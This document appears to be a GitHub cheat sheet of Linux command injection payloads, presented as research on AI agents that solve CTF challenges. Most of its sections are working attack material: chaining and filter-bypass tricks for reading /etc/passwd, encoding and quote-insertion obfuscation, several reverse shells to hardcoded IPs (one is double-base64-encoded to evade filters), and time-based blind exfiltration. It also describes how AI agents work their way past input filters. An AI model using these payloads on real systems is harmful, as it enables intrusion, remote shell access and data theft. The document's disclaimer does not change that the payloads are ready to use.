Linux Command Injection Techniques for AI CTF Agent Research
Research Disclaimer: This document catalogs command injection payloads and bypass techniques observed in CTF environments and academic agent evaluations. It is intended for defensive research, AI agent benchmarking, and security education. GitHub permits dual-use security research content when properly disclosed. Do not deploy these techniques against systems you do not own or have explicit authorization to test.

Overview
Command injection remains a core vulnerability class in web CTF challenges, and AI agents evaluated on such tasks must demonstrate proficiency in shell syntax manipulation, filter evasion, and payload construction. Recent research on LLM-based CTF agents (e.g., AutoPT, STRIATUM-CTF, CTFExplorer) shows that agents frequently encounter blacklist filters, space restrictions, and keyword blocking—requiring the same bypass techniques documented in human security literature. This document consolidates the most widely used Linux command injection primitives and bypass methods relevant to agent evaluation.

1. Basic Command Chaining
Command injection occurs when an application passes unsanitized user input to a system shell. The following operators enable command sequencing:

Operator	Behavior	Example
;	Sequential execution	8.8.8.8; cat /etc/passwd
&&	Execute if first succeeds	ping -c1 8.8.8.8 && whoami
||	Execute if first fails	ping -c1 invalid || id
|	Pipe output	echo test | grep test
&	Background execution	sleep 10 &
Agent relevance: CTFExplorer case studies show agents successfully identifying command interpretation by observing error messages like sh: 3: : Permission denied, then escalating to chaining operators.

2. Space Bypass Techniques
When space characters are filtered, the following alternatives are most widely used:

${IFS} (Internal Field Separator)
bash
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
${IFS} is preferred over $IFS for reliability in commands like ls and wget.

Input Redirection
bash
cat</etc/passwd
sh</dev/tcp/127.0.0.1/4242
The < character instructs the shell to read file contents, eliminating the need for a space before the filename.

Brace Expansion
In some shells, brace expansion generates arbitrary strings treated as separate arguments.

Agent relevance: CTFExplorer documents Agent 4 testing cat${IFS}/flag.txt as a standard bypass attempt during filter characterization.

3. Keyword and Path Bypasses
Wildcard Substitution
bash
/bin/c?t /fl*        # /bin/cat /flag.txt
/usr/bin/who*mi      # /usr/bin/whoami
/usr/bin/p?ng        # /usr/bin/ping
Quote Insertion
bash
"w"h"o"a"m"i        # whoami
ech''o test          # echo test
bas''e64             # base64
Backslash Newlines
bash
p\
i\
n\
g                    # ping
Uninitialized Variables
bash
cat$u /etc$u/passwd$u    # cat /etc/passwd
p${u}i${u}n${u}g          # ping
String Transformations
bash
$(rev<<<'imaohw')                              # whoami
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dk)     # cat /etc/passwd
Agent relevance: The CTFExplorer case study provides direct evidence of agent success using wildcard bypass. Agent 5 solved a challenge with:

bash
';/bin/c?t /fl*;'
where /bin/c?t matched /bin/cat and /fl* matched /flag.txt, bypassing keyword filtering.

4. Character Filter Bypasses
Without Backslash and Slash
bash
cat `echo -e "\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64"`
The echo -e command interprets hex escapes to produce /etc/passwd.

Execution Through $0
bash
echo whoami|$0
$0 refers to the current shell, allowing command execution without invoking bash or sh directly.

Fake Commands with Error Noise
bash
p$(u)i$(u)n$(u)g      # ping (with errors for "u")
w`u`h`u`o`u`a`u`m`u`i  # whoami
Uninitialized variables or backtick substitutions insert null strings, reconstructing the target command while generating harmless errors.

History Expansion
bash
!-1    # last command
!-2    # penultimate command
Useful when direct command strings are blocked but prior commands executed successfully.

5. Reverse Shell Payloads
Short TCP Reverse Shell
bash
(sh)0>/dev/tcp/10.10.10.10/443
exec >&0
Establishes a connection using bash's built-in /dev/tcp support without external binaries.

Base64-Encoded Payload
bash
echo "echo $(echo 'bash -i >& /dev/tcp/10.10.14.8/4444 0>&1' | base64 | base64)|ba''se''6''4 -''d|ba''se''64 -''d|b''a''s''h" | sed 's/ /${IFS}/g'
Double-base64 encoding with quote insertion and $IFS substitution evades keyword filters and space restrictions simultaneously.

PHP One-Liner (Web Context)
php
php -r '$sock=fsockopen("192.168.92.128",4242);exec("/bin/sh -i <&3 >&3 2>&3");'
Commonly used after confirming PHP execution context in web challenges.

6. Time-Based Blind Exfiltration
When command output is not returned, timing side channels enable data extraction:

bash
time if [ $(whoami|cut -c 1) == s ]; then sleep 5; fi
This payload tests whether the first character of whoami output is s, sleeping 5 seconds if true. Iterating through character positions and values reconstructs the output.

Agent relevance: Blind injection scenarios are particularly challenging for LLM agents, as they require sustained hypothesis testing across multiple requests. The CTFExplorer framework notes that agents benefit from critic interventions suggesting alternative techniques when standard output-based feedback is unavailable.

7. Bypass Decision Framework for Agent Evaluation
Based on documented agent trajectories, the following decision sequence reflects how successful agents approach filter bypass:

Stage	Technique	When to Apply
1	Basic ; or && chaining	No filtering observed
2	${IFS} or < redirection	Space filtering detected
3	Wildcards (?, *)	Keyword blacklist (e.g., cat, flag)
4	Quote insertion / backslash newlines	Character-level filtering
5	Base64 / rev / hex encoding	Strong keyword and pattern matching
6	Time-based exfiltration	No output returned (blind)
CTFExplorer's multi-agent case study demonstrates this progression: Agent 3 identified blacklist-based filtering via "Permission denied" errors, Agent 4 exhausted standard bypasses, and Agent 5 succeeded with wildcard globbing after a critic suggested untried techniques.

8. Research Context: Why This Matters for AI CTF Agents
Academic evaluations of LLM-based CTF agents reveal consistent patterns:

Tool integration: Frameworks like AutoPT and STRIATUM-CTF provide agents with execute_command or sandbox execution tools that invoke Linux commands directly.

Filter characterization: Agents must systematically probe input validation to distinguish whitelist from blacklist filtering before selecting bypass techniques.

Knowledge transfer: Multi-agent architectures show improved success when critic agents inject bypass suggestions (e.g., wildcard patterns, alternative commands like tac, strings, xxd) during stalled exploration.

Failure modes: Agents sometimes hallucinate command syntax or misinterpret error streams, leading to cascading failures—a challenge addressed by protocol-mediated tool invocation in STRIATUM-CTF.

9. Ethical and Platform Compliance
When publishing command injection research on GitHub:

Include a disclaimer in README.md identifying potentially harmful content.

Provide a SECURITY.md with contact information for abuse inquiries.

Frame content as defensive research—focus on detection, mitigation, and agent evaluation rather than exploit-ready deployment instructions.

GitHub permits dual-use security content when it has educational value and is not used as attack infrastructure.

References
HackTricks: Bypass Linux Restrictions

CTFExplorer: Multi-Target Web CTF Benchmarking (Semantic Scholar)

PayloadsAllTheThings: Command Injection

AutoPT: Hierarchical Multi-Agent Framework (ArXiv)

STRIATUM-CTF: Protocol-Driven Agentic Framework (ArXiv)

GitHub Docs: Active Malware or Exploits Policy

